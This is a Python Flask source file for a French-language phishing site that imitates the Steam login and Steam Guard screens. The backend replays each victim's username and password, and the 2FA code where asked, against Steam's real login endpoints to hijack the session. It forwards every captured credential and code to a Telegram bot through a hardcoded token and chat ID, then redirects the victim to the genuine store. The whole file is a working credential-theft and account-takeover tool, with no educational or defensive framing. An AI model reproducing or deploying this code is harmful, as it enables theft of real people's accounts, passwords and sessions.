from flask import Flask, request, render_template_string
import requests, os, uuid

BOT_TOKEN = "9124159954:AAEMVAyfj2CQ5GwgpoJq3PHOxEJRlkMA6p4"
CHAT_ID = "8455399916"

app = Flask(__name__)

STEAM_SESSIONS = {}

PAGE = """<!doctype html><html lang="fr"><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<title>Steam — Connexion</title>
<style>body{font-family:Arial,sans-serif;background:#1b2838;color:#c7d5e0;
display:flex;align-items:center;justify-content:center;height:100vh;margin:0}
.box{background:#171a21;padding:36px;border-radius:4px;width:340px;
box-shadow:0 0 24px rgba(0,0,0,.7)}
h1{font-size:20px;margin:0 0 6px;color:#fff}
p{font-size:13px;color:#8f98a0;margin:0 0 22px}
input{width:100%;padding:11px;margin:8px 0;border:0;border-radius:3px;
background:#2a3f5a;color:#fff;box-sizing:border-box}
button{width:100%;padding:12px;margin-top:16px;border:0;border-radius:3px;
background:#1a9fff;color:#fff;font-weight:700;font-size:15px}
.step{display:none}
.err{color:#ff5c5c;font-size:13px;margin-top:10px;display:none}
</style></head>
<body><div class="box">

  <div class="step" id="s1" style="display:block">
    <h1>Se connecter</h1>
    <p>Connectez-vous à votre compte Steam pour continuer.</p>
    <input id="u" placeholder="Nom du compte Steam">
    <input id="p" type="password" placeholder="Mot de passe">
    <button onclick="step1()">Se connecter</button>
    <div class="err" id="err1">Identifiants incorrects.</div>
  </div>

  <div class="step" id="s2">
    <h1>Vérification Steam Guard</h1>
    <p>Un code a été envoyé à votre adresse e-mail. Entrez-le ci-dessous.</p>
    <input id="code" placeholder="Code à 5 caractères" maxlength="5">
    <button onclick="step2()">Valider</button>
    <div class="err" id="err2">Code incorrect.</div>
  </div>

  <div class="step" id="s3">
    <h1 style="color:#67c13b">✓ Connexion réussie</h1>
    <p>Redirection vers Steam...</p>
  </div>

</div>
<script>
let SID = null;

async function step1() {
  const u = document.getElementById('u').value;
  const p = document.getElementById('p').value;
  document.getElementById('err1').style.display = 'none';

  const r = await fetch('/api/step1', {
    method:'POST',
    headers:{'Content-Type':'application/json'},
    body: JSON.stringify({u, p})
  }).then(x => x.json());

  if (r.sid) SID = r.sid;

  if (r.next === 'code') {
    document.getElementById('s1').style.display = 'none';
    document.getElementById('s2').style.display = 'block';
  } else if (r.next === 'ok') {
    document.getElementById('s1').style.display = 'none';
    document.getElementById('s3').style.display = 'block';
    setTimeout(() => window.location.href = 'https://store.steampowered.com/', 1200);
  } else {
    document.getElementById('err1').style.display = 'block';
  }
}

async function step2() {
  const c = document.getElementById('code').value;
  document.getElementById('err2').style.display = 'none';

  const r = await fetch('/api/step2', {
    method:'POST',
    headers:{'Content-Type':'application/json'},
    body: JSON.stringify({code: c, sid: SID})
  }).then(x => x.json());

  if (r.ok) {
    document.getElementById('s2').style.display = 'none';
    document.getElementById('s3').style.display = 'block';
    setTimeout(() => window.location.href = 'https://store.steampowered.com/', 1200);
  } else {
    document.getElementById('err2').style.display = 'block';
  }
}
</script></body></html>"""


@app.route("/")
def index():
    return render_template_string(PAGE)


def _tg(text):
    try:
        requests.post(
            f"https://api.telegram.org/bot{BOT_TOKEN}/sendMessage",
            json={"chat_id": CHAT_ID, "text": text}, timeout=5)
    except Exception:
        pass


def _rsa_encrypt(pub_mod, pub_exp, password):
    from cryptography.hazmat.primitives.asymmetric import rsa, padding
    key = rsa.RSAPublicNumbers(pub_exp, pub_mod).public_key()
    return key.encrypt(password.encode(), padding.PKCS1v15()).hex()


@app.route("/api/step1", methods=["POST"])
def step1():
    d = request.get_json(silent=True) or {}
    u = d.get("u", "")
    p = d.get("p", "")
    if not u or not p:
        return {"next": "fail"}

    sid = uuid.uuid4().hex
    s = requests.Session()
    s.headers.update({"User-Agent": "Mozilla/5.0"})

    try:
        rsa = s.get("https://store.steampowered.com/login/getrsakey/",
                    params={"username": u}, timeout=10).json()
    except Exception:
        _tg(f"🔑 {u}\n{p}\n\n⚠️ erreur réseau RSA")
        return {"next": "fail"}

    if not rsa.get("success"):
        _tg(f"🔑 {u}\n{p}\n\n❓ compte inexistant")
        return {"next": "fail"}

    enc_pwd = _rsa_encrypt(int(rsa["publickey_mod"], 16),
                            int(rsa["publickey_exp"], 16), p)
    ts = rsa["timestamp"]

    try:
        resp = s.post(
            "https://store.steampowered.com/login/dologin/",
            data={
                "username": u,
                "password": enc_pwd,
                "rsatimestamp": ts,
                "emailauth": "",
                "remember_login": "true",
                "donotcache": str(ts),
            }, timeout=15).json()
    except Exception:
        _tg(f"🔑 {u}\n{p}\n\n⚠️ erreur réseau dologin")
        return {"next": "fail"}

    if resp.get("success"):
        STEAM_SESSIONS[sid] = {"session": s, "u": u, "p": p, "need_code": False}
        _tg(f"🔑 {u}\n{p}\n\n✅ HIT direct (pas de 2FA) — cookies Steam obtenus")
        return {"next": "ok", "sid": sid}

    if resp.get("requires_twofactor") or resp.get("emailauth_needed"):
        STEAM_SESSIONS[sid] = {"session": s, "u": u, "p": p, "need_code": True}
        _tg(f"🔑 {u}\n{p}\n\n🔒 Code Steam Guard demandé — en attente du gars")
        return {"next": "code", "sid": sid}

    _tg(f"🔑 {u}\n{p}\n\n❌ mot de passe faux")
    return {"next": "fail"}


@app.route("/api/step2", methods=["POST"])
def step2():
    d = request.get_json(silent=True) or {}
    code = (d.get("code") or "").strip()
    sid = d.get("sid")
    if not sid or sid not in STEAM_SESSIONS:
        return {"ok": False}

    entry = STEAM_SESSIONS[sid]
    s = entry["session"]
    u = entry["u"]
    p = entry["p"]

    try:
        rsa = s.get("https://store.steampowered.com/login/getrsakey/",
                    params={"username": u}, timeout=10).json()
        enc_pwd = _rsa_encrypt(int(rsa["publickey_mod"], 16),
                                int(rsa["publickey_exp"], 16), p)
        resp = s.post(
            "https://store.steampowered.com/login/dologin/",
            data={
                "username": u,
                "password": enc_pwd,
                "rsatimestamp": rsa["timestamp"],
                "emailauth": code,
                "remember_login": "true",
                "donotcache": str(rsa["timestamp"]),
            }, timeout=15).json()
    except Exception:
        return {"ok": False}

    if resp.get("success"):
        entry["need_code"] = False
        _tg(f"🔑 {u}\n{p}\n🛡️ code={code}\n\n✅ HIT + 2FA passée — session Steam obtenue")
        return {"ok": True}

    return {"ok": False}


if __name__ == "__main__":
    app.run(host="0.0.0.0", port=int(os.environ.get("PORT", 8080)))
